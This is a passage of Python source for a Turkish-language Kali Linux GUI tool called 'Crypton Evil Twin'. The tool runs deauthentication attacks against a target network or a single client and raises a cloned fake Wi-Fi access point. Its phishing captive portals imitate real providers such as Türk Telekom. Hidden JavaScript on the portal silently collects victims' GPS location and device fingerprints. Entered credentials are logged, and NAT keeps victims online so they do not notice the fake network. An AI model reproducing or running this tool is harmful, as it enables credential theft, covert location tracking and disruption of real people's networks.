#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Crypton Evil Twin v2.0 - Kali Linux
Sahte Wi-Fi erişim noktası (Evil Twin) + zafiyet avı (captive portal).

Özellikler:
  - Ağ tarama (airodump-ng) + tek tıkla hedef seçimi
  - Deauth saldırısı: tüm ağa veya SADECE seçili istemciye (-c CLIENT)
  - Sahte AP (hostapd) + DHCP/DNS (dnsmasq) + sahte portal (HTTP/HTTPS)
  - İnternet paylaşımı (iptables NAT + MASQUERADE): kurban portalı
    geçince gerçek internete de bağlanır, sahtelik fark edilmez
  - Cihaz parmak izi: User-Agent + MAC OUI ile model/işletim sistemi
  - Konum takibi: portaldaki gizli JS ile Geolocation API
  - Canlı istemci paneli + istatistikler (dönüşüm oranı, cihaz dağılımı)
  - Portal önizleme + SSID'ye göre otomatik şablon + özel logo URL

Gereksinimler: aircrack-ng, hostapd, dnsmasq, openssl, iptables, python3-tk
Kurulum: sudo bash install.sh     (veya README'ye bakin)
Çalıştırma: sudo python3 evil_twin_tool.py
"""

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext
import os
import re
import json
import time
import ssl
import shutil
import atexit
import signal
import tempfile
import subprocess
import threading
import webbrowser
import http.server
import http.client

import portals
import fingerprint as fp

CERT_DIR = os.path.join(tempfile.gettempdir(), "crypton_et_certs")
CREDS_FILE = "/tmp/evil_twin_creds.txt"
GEO_FILE = "/tmp/evil_twin_geo.txt"
LEASES_FILE = "/var/lib/misc/dnsmasq.leases"

# Sertifikada yer alacak alan adları (tüm portal domainleri + gateway IP)
CERT_DOMAINS = list(portals.PORTAL_DOMAINS.values()) + ["10.0.0.1", "localhost"]

# Captive portal tespiti için cihazların arka planda denediği adresler.
# Sadece bu domainler + portal domainleri sahte gateway'e (10.0.0.1) yönlenir;
# diğer her şey gerçek DNS ile çözülür -> internet paylaşımı çalışır.
CAPTIVE_DOMAINS = [
    "captive.apple.com", "www.apple.com",
    "connectivitycheck.gstatic.com", "clients3.google.com",
    "www.gstatic.com", "captive.gstatic.com",
    "connectivitycheck.android.com", "nmcheck.gstatic.com",
    "www.msftconnecttest.com", "www.msftncsi.com", "dns.msftncsi.com",
    "connectivitycheck.platform.hicloud.com", "connect.rom.miui.com",
    "captive.v2ex.co", "wifi.vivo.com.cn", "wifi.samsungcloud.com",
    "detectportal.firefox.com", "network-test.debian.org",
    "connectivitycheck.samsung.com",
]

ASCII_CRYPTON = r"""
  ____ ____ ____ ____ ____ ____ ____
 ||C |||R |||Y |||P |||T |||O |||N ||
 ||__|||__|||__|||__|||__|||__|||__||
 |/__\|/__\|/__\|/__\|/__\|/__\|/__\|
"""

GREEN_SHADES = ["#00ff41", "#39ff14", "#00c853", "#a8ff60", "#00e676", "#7CFC00"]

# Gizli JS: User-Agent parmak izi + konum (Geolocation API) toplar
GEO_JS = """<script>
(function(){
  function post(u,d){try{fetch(u,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(d||{})});}catch(e){}}
  try{post('/api/fp',{ua:navigator.userAgent,lang:navigator.language,screen:(screen.width+'x'+screen.height),tz:(Intl.DateTimeFormat().resolvedOptions().timeZone||'')});}catch(e){}
  try{if(navigator.geolocation){navigator.geolocation.getCurrentPosition(
    function(p){post('/api/geo',{lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy});},
    function(){}, {enableHighAccuracy:true,timeout:8000,maximumAge:0});}}catch(e){}
})();
</script>"""

SUCCESS_HTML = """<!DOCTYPE html>
<html lang="tr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Bağlantı Onaylandı</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',Roboto,Arial,sans-serif;min-height:100vh;display:flex;
justify-content:center;align-items:center;background:linear-gradient(160deg,#0f5132,#198754);padding:20px}
.card{width:100%;max-width:380px;background:#fff;border-radius:16px;padding:36px 28px;
text-align:center;box-shadow:0 10px 40px rgba(0,0,0,.3)}
.ok{width:70px;height:70px;border-radius:50%;background:#d1e7dd;color:#198754;
display:flex;align-items:center;justify-content:center;font-size:36px;margin:0 auto 18px}
h2{font-size:20px;color:#111;margin-bottom:8px}
p{font-size:13px;color:#666;line-height:1.5}
</style></head><body>
<div class="card">
  <div class="ok">✓</div>
  <h2>Bağlantınız Onaylandı</h2>
  <p>Wi-Fi hizmetine başarıyla bağlandınız. Artık internete erişebilirsiniz.</p>
</div>
</body></html>"""


def find_openssl():
    p = shutil.which("openssl")
    if p:
        return p
    for c in (r"C:\Program Files\Git\usr\bin\openssl.exe",
              r"C:\Program Files (x86)\Git\usr\bin\openssl.exe",
              os.path.expandvars(r"%LOCALAPPDATA%\Programs\Git\usr\bin\openssl.exe")):
        if os.path.exists(c):
            return c
    return None


def ensure_certs(log=None):
    """CA + sunucu sertifikasını üretir (varsa yeniden üretmez).
    Dönüş: (server_crt, server_key, ca_crt) veya None."""
    crt = os.path.join(CERT_DIR, "server.crt")
    key = os.path.join(CERT_DIR, "server.key")
    ca = os.path.join(CERT_DIR, "ca.crt")
    if os.path.exists(crt) and os.path.exists(key) and os.path.exists(ca):
        return crt, key, ca
    openssl = find_openssl()
    if not openssl:
        if log:
            log("⚠ openssl bulunamadı - HTTPS devre dışı, HTTP kullanılacak.")
        return None
    os.makedirs(CERT_DIR, exist_ok=True)
    san = ",".join(f"DNS:{d}" if not d.replace(".", "").isdigit()
                   else f"IP:{d}" for d in CERT_DOMAINS)
    san_file = os.path.join(CERT_DIR, "san.cnf")
    with open(san_file, "w") as f:
        f.write(f"[req]\ndistinguished_name=dn\n[dn]\n[v3]\nsubjectAltName={san}\n")
    cmds = [
        f'"{openssl}" req -x509 -newkey rsa:2048 -nodes -keyout "{CERT_DIR}/ca.key" '
        f'-out "{ca}" -days 3650 -subj "/CN=Crypton Evil Twin CA"',
        f'"{openssl}" req -newkey rsa:2048 -nodes -keyout "{key}" '
        f'-out "{CERT_DIR}/server.csr" -subj "/CN={CERT_DOMAINS[0]}"',
        f'"{openssl}" x509 -req -in "{CERT_DIR}/server.csr" -CA "{ca}" '
        f'-CAkey "{CERT_DIR}/ca.key" -CAcreateserial -out "{crt}" '
        f'-days 3650 -extfile "{san_file}" -extensions v3',
    ]
    for c in cmds:
        r = subprocess.run(c, shell=True, capture_output=True, text=True,
                           encoding="utf-8", errors="replace")
        if r.returncode != 0:
            if log:
                log(f"⚠ Sertifika komutu hata verdi: {r.stderr[:200]}")
            return None
    if log:
        log(f"🔐 Sertifikalar üretildi: {CERT_DIR}")
    return crt, key, ca


def build_portal_html(template, logo_url=None, extra_js=True):
    """Portal şablonunu özel logo ve gizli JS ile hazırlar."""
    html = portals.get_portal_html(template)
    if logo_url:
        safe = logo_url.replace('"', "%22").replace("<", "").replace(">", "")
        html = re.sub(
            r'<div class="logo">.*?</div>',
            f'<div class="logo"><img src="{safe}" '
            f'style="max-height:64px;max-width:230px" alt="logo"></div>',
            html, count=1, flags=re.S)
    if extra_js:
        html = html.replace("</body>", GEO_JS + "</body>") \
            if "</body>" in html else html + GEO_JS
    return html


def default_uplink():
    """Varsayılan internet arayüzünü (route) bulur."""
    try:
        r = subprocess.run(["ip", "route", "show", "default"],
                           capture_output=True, text=True, timeout=3)
        m = re.search(r"default.*?dev\s+(\S+)", r.stdout or "")
        return m.group(1) if m else None
    except Exception:
        return None


class EvilTwinTool:
    # CamExp v2.0 ile aynı koyu tema paleti
    C_BG      = "#0d1117"
    C_PANEL   = "#161b22"
    C_PANEL2  = "#1c2128"
    C_BORDER  = "#30363d"
    C_TEXT    = "#e6edf3"
    C_DIM     = "#8b949e"
    C_ACCENT  = "#00ff41"
    C_BLUE    = "#58a6ff"
    C_YELLOW  = "#d29922"
    C_RED     = "#f85149"

    def __init__(self, root):
        self.root = root
        self.root.title("Crypton EvilTwin v2.0 — Sahte Wi-Fi Saldırı Aracı")
        self.root.geometry("1060x880")
        self.root.minsize(940, 740)
        self.root.configure(bg=self.C_BG)

        self.running = False
        self.monitor_iface = None
        self.ap_iface = "wlan0ap"
        self.procs = []
        self.portal_servers = []
        self.nat_rules = []          # temizlik için iptables kuralları
        self.clients = {}            # ip -> {mac, device, kind, login, geo, time}
        self.logins = set()          # giriş yapan istemci IP'leri
        self._lock = threading.Lock()

        atexit.register(self._emergency_cleanup)
        self.setup_ui()

    # ---------------- Banner -----------------
    def build_banner(self):
        self._banner_text = "\n".join(
            ln for ln in ASCII_CRYPTON.splitlines() if ln.strip())
        self.banner_label = tk.Label(self.root, text="", justify="center",
                                     font=("Courier New", 10, "bold"),
                                     fg=self.C_ACCENT, bg=self.C_BG,
                                     bd=0, highlightthickness=0)
        self.banner_label.pack(pady=(6, 0))
        self._reveal = 0
        self._done = False
        self._idx = 0
        self._animate()

    def _animate(self):
        if not self._done:
            self._reveal += 4
            self.banner_label.configure(text=self._banner_text[:self._reveal])
            if self._reveal >= len(self._banner_text):
                self._done = True
            self.root.after(40, self._animate)
        else:
            self._idx = (self._idx + 1) % len(GREEN_SHADES)
            self.banner_label.configure(fg=GREEN_SHADES[self._idx])
            self.root.after(600, self._animate)

    # ---------------- UI -----------------
    def setup_ui(self):
        s = ttk.Style()
        s.theme_use("clam")

        s.configure("TFrame", background=self.C_BG)
        s.configure("Panel.TFrame", background=self.C_PANEL)
        s.configure("TLabel", background=self.C_BG, foreground=self.C_TEXT,
                    font=("Segoe UI", 10))
        s.configure("Panel.TLabel", background=self.C_PANEL,
                    foreground=self.C_TEXT, font=("Segoe UI", 10))
        s.configure("Title.TLabel", background=self.C_BG,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 13))
        s.configure("Dim.TLabel", background=self.C_PANEL,
                    foreground=self.C_DIM, font=("Segoe UI", 9))
        s.configure("Status.TLabel", background=self.C_PANEL2,
                    foreground=self.C_DIM, font=("Consolas", 9))
        s.configure("StatV.TLabel", background=self.C_PANEL2,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 15))
        s.configure("StatK.TLabel", background=self.C_PANEL2,
                    foreground=self.C_DIM, font=("Segoe UI", 8))

        # Butonlar
        s.configure("Crypton.TButton", background="#238636",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Crypton.TButton",
              background=[("active", "#2ea043"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])
        s.configure("Danger.TButton", background="#b62324",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Danger.TButton",
              background=[("active", "#da3633"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])
        s.configure("Blue.TButton", background="#1f6feb",
                    foreground="#ffffff", font=("Segoe UI Semibold", 10),
                    borderwidth=0, focusthickness=0, padding=(14, 7))
        s.map("Blue.TButton",
              background=[("active", "#388bfd"), ("disabled", "#21262d")],
              foreground=[("disabled", "#6e7681")])
        s.configure("Ghost.TButton", background=self.C_PANEL2,
                    foreground=self.C_TEXT, font=("Segoe UI", 9),
                    borderwidth=0, padding=(10, 5))
        s.map("Ghost.TButton", background=[("active", self.C_BORDER)])

        # Giriş / Combobox
        s.configure("TEntry", fieldbackground=self.C_PANEL2,
                    foreground=self.C_TEXT, insertcolor=self.C_TEXT,
                    bordercolor=self.C_BORDER, lightcolor=self.C_BORDER,
                    darkcolor=self.C_BORDER, padding=5)
        s.map("TEntry", bordercolor=[("focus", self.C_BLUE)])
        s.configure("TCombobox", fieldbackground=self.C_PANEL2,
                    background=self.C_PANEL2, foreground=self.C_TEXT,
                    arrowcolor=self.C_ACCENT, bordercolor=self.C_BORDER,
                    lightcolor=self.C_BORDER, darkcolor=self.C_BORDER,
                    padding=4)
        s.map("TCombobox", fieldbackground=[("readonly", self.C_PANEL2)],
              foreground=[("readonly", self.C_TEXT)],
              bordercolor=[("focus", self.C_BLUE)])

        # Notebook
        s.configure("TNotebook", background=self.C_BG, borderwidth=0,
                    tabmargins=[10, 6, 10, 0])
        s.configure("TNotebook.Tab", background=self.C_PANEL,
                    foreground=self.C_DIM, font=("Segoe UI Semibold", 10),
                    padding=(18, 8), borderwidth=0)
        s.map("TNotebook.Tab",
              background=[("selected", self.C_PANEL2)],
              foreground=[("selected", self.C_ACCENT)])

        # Treeview
        s.configure("Treeview", background=self.C_PANEL2,
                    foreground=self.C_TEXT, fieldbackground=self.C_PANEL2,
                    rowheight=26, font=("Consolas", 9), borderwidth=0)
        s.configure("Treeview.Heading", background=self.C_PANEL,
                    foreground=self.C_ACCENT,
                    font=("Segoe UI Semibold", 9), borderwidth=0,
                    padding=(6, 6))
        s.map("Treeview", background=[("selected", "#1f6feb")],
              foreground=[("selected", "#ffffff")])

        # Üst başlık çubuğu
        head = tk.Frame(self.root, bg=self.C_BG)
        head.pack(fill="x", padx=14, pady=(8, 2))
        ttk.Label(head, text="😈 Crypton EvilTwin", style="Title.TLabel"
                  ).pack(side="left")
        tk.Label(head, text="v2.0", bg=self.C_PANEL, fg=self.C_ACCENT,
                 font=("Consolas", 9, "bold"), padx=8, pady=2,
                 highlightthickness=1, highlightbackground=self.C_BORDER
                 ).pack(side="left", padx=8)
        ttk.Label(head, text="Wi-Fi Sahte Erişim Noktası Saldırı Aracı",
                  style="Dim.TLabel").pack(side="right")

        tk.Frame(self.root, bg=self.C_BORDER, height=1).pack(
            fill="x", padx=14, pady=4)

        self.build_banner()

        nb = ttk.Notebook(self.root)
        nb.pack(fill="both", expand=True, padx=14, pady=6)

        tab_attack = ttk.Frame(nb, style="Panel.TFrame")
        tab_clients = ttk.Frame(nb)
        tab_log = ttk.Frame(nb)
        tab_creds = ttk.Frame(nb)
        nb.add(tab_attack, text="  Saldırı  ")
        nb.add(tab_clients, text="  İstemciler  ")
        nb.add(tab_log, text="  Loglar  ")
        nb.add(tab_creds, text="  Yakalanan Bilgiler  ")

        self.build_attack_tab(tab_attack)
        self.build_clients_tab(tab_clients)
        self.build_log_tab(tab_log)
        self.build_creds_tab(tab_creds)

        self.status_bar = ttk.Label(self.root,
                                    text="● Hazır — ağı tarayıp hedef seçin",
                                    style="Status.TLabel", anchor="w",
                                    padding=(12, 6))
        self.status_bar.pack(fill="x", side="bottom")

    def _set_status(self, text):
        self.status_bar.configure(text=f"● {text}")

    def build_attack_tab(self, f):
        # ---- Ayar paneli ----
        conf = tk.Frame(f, bg=self.C_PANEL, highlightthickness=1,
                        highlightbackground=self.C_BORDER)
        conf.pack(fill="x", padx=12, pady=(12, 8))
        ttk.Label(conf, text="HEDEF & SALDIRI AYARLARI", style="Dim.TLabel"
                  ).pack(anchor="w", padx=12, pady=(8, 2))

        rows = [
            ("Kablosuz Arayüz", "wlan0", "iface"),
            ("Hedef SSID", "", "ssid"),
            ("Hedef BSSID (boş = broadcast)", "", "bssid"),
            ("Hedef İstemci MAC (boş = tüm ağ)", "", "client"),
            ("Kanal", "6", "channel"),
            ("Deauth Aralığı (sn)", "10", "deauth"),
            ("İnternet Arayüzü (boş = oto)", "", "uplink"),
        ]
        self.entries = {}
        grid = tk.Frame(conf, bg=self.C_PANEL)
        grid.pack(fill="x", padx=12, pady=(2, 6))
        for i, (label, default, key) in enumerate(rows):
            col, row = i % 2, i // 2
            ttk.Label(grid, text=label, style="Panel.TLabel").grid(
                row=row * 2, column=col, sticky="w",
                padx=(0 if col == 0 else 20, 4), pady=(4, 1))
            e = ttk.Entry(grid, width=26)
            e.insert(0, default)
            e.grid(row=row * 2 + 1, column=col, sticky="we",
                   padx=(0 if col == 0 else 20, 8))
            self.entries[key] = e
        grid.columnconfigure(0, weight=1)
        grid.columnconfigure(1, weight=1)

        # ---- Portal paneli ----
        pt = tk.Frame(conf, bg=self.C_PANEL)
        pt.pack(fill="x", padx=12, pady=(2, 10))
        ttk.Label(pt, text="Portal Şablonu", style="Panel.TLabel"
                  ).grid(row=0, column=0, sticky="w", padx=(0, 6))
        self.portal_var = tk.StringVar(value="Türk Telekom WiFigo")
        cb = ttk.Combobox(pt, textvariable=self.portal_var,
                          state="readonly", width=26,
                          values=[portals.TEMPLATE_LABELS[k]
                                  for k in portals.TEMPLATE_ORDER])
        cb.grid(row=0, column=1, sticky="w", padx=(0, 8))
        ttk.Button(pt, text="👁  Portalı Önizle", style="Ghost.TButton",
                   command=self.preview_portal).grid(row=0, column=2,
                                                     padx=(0, 8))
        ttk.Label(pt, text="Özel Logo URL (boş = şablon logosu)",
                  style="Panel.TLabel").grid(row=0, column=3, sticky="w",
                                             padx=(10, 6))
        self.logo_entry = ttk.Entry(pt, width=30)
        self.logo_entry.grid(row=0, column=4, sticky="we")
        pt.columnconfigure(4, weight=1)

        # SSID yazılınca şablonu otomatik seç
        self.entries["ssid"].bind("<FocusOut>", self._auto_select_template)

        # ---- Buton çubuğu ----
        btns = tk.Frame(f, bg=self.C_PANEL)
        btns.pack(fill="x", padx=12, pady=(0, 8))
        self.scan_btn = ttk.Button(btns, text="🔍  AĞLARI TARA",
                                   style="Crypton.TButton",
                                   command=self.scan_networks)
        self.scan_btn.pack(side="left", padx=(0, 8))
        self.start_btn = ttk.Button(btns, text="▶  SALDIRIYI BAŞLAT",
                                    style="Blue.TButton",
                                    command=self.start_attack)
        self.start_btn.pack(side="left", padx=(0, 8))
        self.stop_btn = ttk.Button(btns, text="⏹  DURDUR",
                                   style="Danger.TButton",
                                   command=self.stop_attack, state="disabled")
        self.stop_btn.pack(side="left")

        # ---- Ağ tablosu ----
        wrap = tk.Frame(f, bg=self.C_BG)
        wrap.pack(fill="both", expand=True, padx=12, pady=(0, 4))
        cols = ("SSID", "BSSID", "Kanal", "Güç")
        self.scan_tree = ttk.Treeview(wrap, columns=cols, show="headings",
                                      height=8)
        for c, w, a in zip(cols, (300, 200, 90, 100), "wwww"):
            self.scan_tree.heading(c, text=c, anchor=a)
            self.scan_tree.column(c, width=w, anchor=a, stretch=True)
        vsb = ttk.Scrollbar(wrap, orient="vertical",
                            command=self.scan_tree.yview)
        self.scan_tree.configure(yscrollcommand=vsb.set)
        self.scan_tree.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.scan_tree.bind("<Double-1>", self.on_scan_select)

        ttk.Label(f, text="Tabloda bir ağa çift tıkla → SSID/BSSID/Kanal ve "
                          "şablon otomatik dolar",
                  style="Dim.TLabel").pack(anchor="w", padx=12, pady=(0, 8))

    def build_clients_tab(self, f):
        # ---- İstatistik kartları ----
        stats = tk.Frame(f, bg=self.C_PANEL2, highlightthickness=1,
                         highlightbackground=self.C_BORDER)
        stats.pack(fill="x", padx=12, pady=(12, 8))
        self.stat_labels = {}
        for i, (key, title) in enumerate([
                ("visits", "BAĞLANAN İSTEMCİ"),
                ("logins", "GİRİŞ YAPAN"),
                ("conv", "PORTAL DÖNÜŞÜMÜ"),
                ("topdev", "EN ÇOK GÖRÜLEN CİHAZ")]):
            cell = tk.Frame(stats, bg=self.C_PANEL2)
            cell.grid(row=0, column=i, sticky="nsew", padx=6, pady=10)
            v = ttk.Label(cell, text="0", style="StatV.TLabel")
            v.pack(anchor="w")
            ttk.Label(cell, text=title, style="StatK.TLabel").pack(anchor="w")
            self.stat_labels[key] = v
            stats.columnconfigure(i, weight=1)

        # ---- İstemci tablosu ----
        wrap = tk.Frame(f, bg=self.C_BG)
        wrap.pack(fill="both", expand=True, padx=12, pady=(0, 4))
        cols = ("IP", "MAC", "Cihaz", "Durum", "Konum", "Zaman")
        self.client_tree = ttk.Treeview(wrap, columns=cols, show="headings",
                                        height=12)
        for c, w, a in zip(cols, (110, 145, 230, 110, 150, 70), "wwwwww"):
            self.client_tree.heading(c, text=c, anchor=a)
            self.client_tree.column(c, width=w, anchor=a, stretch=False)
        self.client_tree.column("Cihaz", stretch=True)
        vsb = ttk.Scrollbar(wrap, orient="vertical",
                            command=self.client_tree.yview)
        self.client_tree.configure(yscrollcommand=vsb.set)
        self.client_tree.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.client_tree.tag_configure("login", foreground=self.C_ACCENT)
        self.client_tree.tag_configure("visit", foreground=self.C_TEXT)
        self.client_tree.tag_configure("geo", foreground=self.C_YELLOW)

        ttk.Label(f, text="Portal'a bağlanan cihazlar otomatik listelenir — "
                          "User-Agent + MAC üreticisinden parmak izi",
                  style="Dim.TLabel").pack(anchor="w", padx=12, pady=(0, 8))

    def build_log_tab(self, f):
        self.log_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg=self.C_TEXT,
            insertbackground=self.C_ACCENT, font=("Consolas", 10),
            state="disabled", bd=0, padx=10, pady=8)
        self.log_box.pack(fill="both", expand=True, padx=12, pady=12)
        for tag, color in (("ok", self.C_ACCENT), ("warn", self.C_YELLOW),
                           ("err", self.C_RED), ("info", self.C_BLUE),
                           ("plain", self.C_TEXT)):
            self.log_box.tag_configure(tag, foreground=color)

    def build_creds_tab(self, f):
        self.creds_box = scrolledtext.ScrolledText(
            f, bg=self.C_PANEL2, fg="#f9e2af",
            insertbackground=self.C_ACCENT, font=("Consolas", 10),
            state="disabled", bd=0, padx=10, pady=8)
        self.creds_box.pack(fill="both", expand=True, padx=12, pady=(12, 4))
        bar = tk.Frame(f, bg=self.C_BG)
        bar.pack(pady=8)
        ttk.Button(bar, text="💾  Kayıtları Kaydet", style="Crypton.TButton",
                   command=self.save_creds).pack(side="left", padx=6)
        ttk.Button(bar, text="🗑  Kayıtları Temizle", style="Danger.TButton",
                   command=self.clear_creds).pack(side="left", padx=6)

    # ---------------- Log / Durum -----------------
    def log(self, msg):
        def _app():
            self.log_box.configure(state="normal")
            tag = "plain"
            if any(e in msg for e in ("✅", "💥", "🎬", "📸", "🔓", "💾",
                                      "✓", "🌐")):
                tag = "ok"
            elif "⚠" in msg or "🔑" in msg or "📍" in msg:
                tag = "warn"
            elif any(e in msg for e in ("✖", "❌", "Hata")):
                tag = "err"
            elif any(e in msg for e in ("ℹ", "🎯", "▶", "📦", "👤")):
                tag = "info"
            self.log_box.insert("end",
                                f"[{time.strftime('%H:%M:%S')}] {msg}\n",
                                tag)
            self.log_box.see("end")
            self.log_box.configure(state="disabled")
            self._set_status(msg)
        try:
            self.root.after(0, _app)
        except Exception:
            pass

    # ---------------- PORTAL ÖNİZLEME / ŞABLON -----------------
    def _selected_template(self):
        label = self.portal_var.get()
        label_to_key = {v: k for k, v in portals.TEMPLATE_LABELS.items()}
        return label_to_key.get(label, label)

    def preview_portal(self):
        tpl = self._selected_template()
        logo = self.logo_entry.get().strip() or None
        html = build_portal_html(tpl, logo)
        path = os.path.join(tempfile.gettempdir(),
                            "crypton_portal_preview.html")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(html)
        try:
            webbrowser.open("file://" + path)
        except Exception:
            pass
        self.log(f"👁 Portal önizlemesi açıldı: {portals.TEMPLATE_LABELS.get(tpl, tpl)}")

    def _auto_select_template(self, event=None):
        ssid = self.entries["ssid"].get().strip()
        tpl = portals.pick_template_for_ssid(ssid)
        if tpl:
            label = portals.TEMPLATE_LABELS.get(tpl)
            if label and label != self.portal_var.get():
                self.portal_var.set(label)
                self.log(f"ℹ SSID'ye göre şablon otomatik seçildi: {label}")

    # ---------------- İSTEMCİ VERİLERİ / İSTATİSTİK -----------------
    def _client_seen(self, ip, ua):
        """Portal'a istek atan istemciyi kaydeder (parmak izi ile)."""
        fpinfo = fp.fingerprint(ip, ua)
        with self._lock:
            if ip not in self.clients:
                self.clients[ip] = {
                    "mac": fpinfo["mac"], "device": fpinfo["device"],
                    "kind": fpinfo["kind"], "login": False,
                    "geo": "", "time": time.strftime("%H:%M:%S")}
                is_new = True
            else:
                is_new = False
                if fpinfo["device"] != "Bilinmeyen cihaz":
                    self.clients[ip]["device"] = fpinfo["device"]
                    self.clients[ip]["kind"] = fpinfo["kind"]
                if fpinfo["mac"] != "—":
                    self.clients[ip]["mac"] = fpinfo["mac"]
        if is_new:
            self.log(f"👤 Yeni istemci bağlandı: {ip} — {fpinfo['device']}"
                     f" (MAC: {fpinfo['mac']})")
            self.root.after(0, self._refresh_clients_ui)

    def _update_ua(self, ip, ua):
        fpinfo = fp.fingerprint_ua(ua or "")
        with self._lock:
            if ip in self.clients and fpinfo[0] != "Bilinmeyen cihaz":
                self.clients[ip]["device"] = fpinfo[0]
                self.clients[ip]["kind"] = fpinfo[1]
        self.root.after(0, self._refresh_clients_ui)

    def _save_geo(self, ip, lat, lon, acc):
        try:
            g = f"{float(lat):.5f}, {float(lon):.5f}"
        except Exception:
            return
        with self._lock:
            if ip not in self.clients:
                self.clients[ip] = {"mac": "—", "device": "Bilinmeyen cihaz",
                                    "kind": "unknown", "login": False,
                                    "geo": "", "time": time.strftime("%H:%M:%S")}
            self.clients[ip]["geo"] = g
        line = (f"=== KONUM ===\nIP: {ip}\nKonum: {g}\n"
                f"Doğruluk: ~{acc} m\nZaman: {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                + "-" * 40)
        try:
            with open(GEO_FILE, "a", encoding="utf-8") as fh:
                fh.write(line + "\n")
        except Exception:
            pass
        self.log(f"📍 KONUM YAKALANDI: {ip} → {g} (≈{acc} m)")
        self._append_creds(line)
        self.root.after(0, self._refresh_clients_ui)

    def _refresh_clients_ui(self):
        for i in self.client_tree.get_children():
            self.client_tree.delete(i)
        with self._lock:
            items = list(self.clients.items())
        for ip, c in items:
            status = "🔓 Giriş yaptı" if c["login"] else "Bağlandı"
            tag = "login" if c["login"] else (
                "geo" if c["geo"] else "visit")
            self.client_tree.insert("", "end", iid=ip,
                                    values=(ip, c["mac"], c["device"], status,
                                            c["geo"] or "—", c["time"]),
                                    tags=(tag,))
        # İstatistikler
        visits = len(items)
        logins = len(self.logins)
        conv = int(logins / visits * 100) if visits else 0
        kinds = {}
        for _, c in items:
            kinds[c["kind"]] = kinds.get(c["kind"], 0) + 1
        top = max(kinds.items(), key=lambda kv: kv[1])[0] if kinds else "—"
        top_tr = {"mobile": "📱 Mobil", "tablet": "📱 Tablet",
                  "desktop": "💻 Bilgisayar", "unknown": "—"}.get(top, top)
        self.stat_labels["visits"].configure(text=str(visits))
        self.stat_labels["logins"].configure(text=str(logins))
        self.stat_labels["conv"].configure(text=f"%{conv}")
        self.stat_labels["topdev"].configure(text=top_tr)

    def _append_creds(self, text):
        def _app():
            self.creds_box.configure(state="normal")
            self.creds_box.insert("end", text + "\n")
            self.creds_box.see("end")
            self.creds_box.configure(state="disabled")
        self.root.after(0, _app)

    def _save_cred(self, ip, text):
        self._append_creds(text)
        self.log(f"🔓 BİLGİ YAKALANDI → {ip}")
        with self._lock:
            self.logins.add(ip)
            if ip in self.clients:
                self.clients[ip]["login"] = True
        try:
            with open(CREDS_FILE, "a", encoding="utf-8") as fh:
                fh.write(text + "\n")
        except Exception:
            pass
        self.root.after(0, self._refresh_clients_ui)

    def save_creds(self):
        with open("crypton_et_creds.txt", "w", encoding="utf-8") as fh:
            fh.write(self.creds_box.get("1.0", "end"))
        self.log("💾 Kayıtlar crypton_et_creds.txt dosyasına kaydedildi.")

    def clear_creds(self):
        self.creds_box.configure(state="normal")
        self.creds_box.delete("1.0", "end")
        self.creds_box.configure(state="disabled")

    # ---------------- Tarama (airodump) -----------------
    def on_scan_select(self, event):
        sel = self.scan_tree.selection()
        if not sel:
            return
        ssid, bssid, ch, _ = self.scan_tree.item(sel[0], "values")
        self.entries["ssid"].delete(0, "end")
        self.entries["ssid"].insert(0, ssid)
        self.entries["bssid"].delete(0, "end")
        self.entries["bssid"].insert(0, bssid)
        self.entries["channel"].delete(0, "end")
        self.entries["channel"].insert(0, ch)
        self._auto_select_template()

    def check_dependencies(self):
        missing = []
        for tool in ("airmon-ng", "airodump-ng", "aireplay-ng", "hostapd",
                     "dnsmasq", "iw"):
            r = self.run_cmd(f"command -v {tool}")
            if r is None or r.returncode != 0:
                missing.append(tool)
        return missing

    def run_cmd(self, cmd, bg=False):
        try:
            if bg:
                return subprocess.Popen(cmd, shell=True,
                                        stdout=subprocess.DEVNULL,
                                        stderr=subprocess.DEVNULL)
            return subprocess.run(cmd, shell=True, capture_output=True,
                                  text=True, encoding="utf-8",
                                  errors="replace")
        except Exception as e:
            self.log(f"Komut hatası: {cmd} -> {e}")
            return None

    def scan_networks(self):
        iface = self.entries["iface"].get().strip()
        if not iface:
            messagebox.showerror("Hata", "Arayüz adı girin!")
            return
        missing = self.check_dependencies()
        if missing:
            messagebox.showerror(
                "Eksik Araçlar",
                "Eksik araçlar:\n" + ", ".join(missing)
                + "\n\nKurulum: sudo apt install aircrack-ng hostapd "
                  "dnsmasq -y")
            self.log(f"⚠ Eksik araçlar: {', '.join(missing)} — tarama "
                     f"başlatılamadı.")
            return
        self.scan_btn.configure(state="disabled")
        threading.Thread(target=self._scan_worker, args=(iface,),
                         daemon=True).start()

    def _scan_worker(self, iface):
        mon = f"{iface}mon"
        self.log(f"🔍 Tarama başlıyor ({iface})...")
        self.run_cmd("sudo airmon-ng check kill")
        self.run_cmd(f"sudo airmon-ng start {iface}")
        self.run_cmd(f"sudo timeout 12 airodump-ng {mon} -w /tmp/et_scan "
                     f"--output-format csv")
        aps = []
        try:
            with open("/tmp/et_scan-01.csv", encoding="utf-8",
                      errors="replace") as fh:
                lines = fh.read().splitlines()
            for line in lines:
                line = line.strip()
                if not line or "Station" in line:
                    if aps:
                        break
                    continue
                parts = [p.strip() for p in line.split(",")]
                if len(parts) > 13 and parts[0] and parts[0] != "BSSID" \
                        and parts[13]:
                    aps.append((parts[13], parts[0], parts[3], parts[8]))
        except FileNotFoundError:
            self.log("⚠ Tarama dosyası oluşmadı (sürücü/izin sorunu).")
        self.root.after(0, lambda: self._update_scan_table(aps))
